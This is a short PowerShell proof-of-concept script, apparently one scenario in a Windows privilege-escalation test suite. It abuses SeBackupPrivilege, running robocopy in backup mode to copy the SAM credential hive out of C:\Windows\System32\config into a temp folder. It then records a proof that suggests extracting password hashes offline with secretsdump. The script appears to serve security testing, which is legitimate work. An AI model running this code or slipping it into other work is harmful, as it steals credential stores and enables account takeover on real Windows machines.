. "$PSScriptRoot\..\_common.ps1"
Write-Host "`n[11] SeBackupPrivilege PoC`n" -ForegroundColor Cyan
if (-not (& "$PSScriptRoot\check.ps1")) { Write-PocResult "Not vulnerable" "OK"; exit 0 }

$dest = Join-Path $env:TEMP "hive_backup_test"
New-Item -ItemType Directory -Path $dest -Force | Out-Null
Write-Host "Attempting backup-mode read of SAM (requires SeBackupPrivilege)...`n"
$robocopy = Start-Process -FilePath "robocopy" -ArgumentList "C:\Windows\System32\config", $dest, "SAM", "/b", "/r:0", "/w:0" -Wait -PassThru -NoNewWindow
if (Test-Path (Join-Path $dest "SAM")) {
    Write-PocResult "VULN: SAM hive copied via backup semantics to $dest" "VULN"
    Write-PocProof -Scenario "11-sebackup" -Extra "SAM copied to $dest — extract hashes offline with secretsdump"
} else {
    Write-PocResult "Backup copy failed (privilege may be present but API blocked)" "INFO"
    Write-PocProof -Scenario "11-sebackup" -Extra "Robocopy exit: $($robocopy.ExitCode)"
}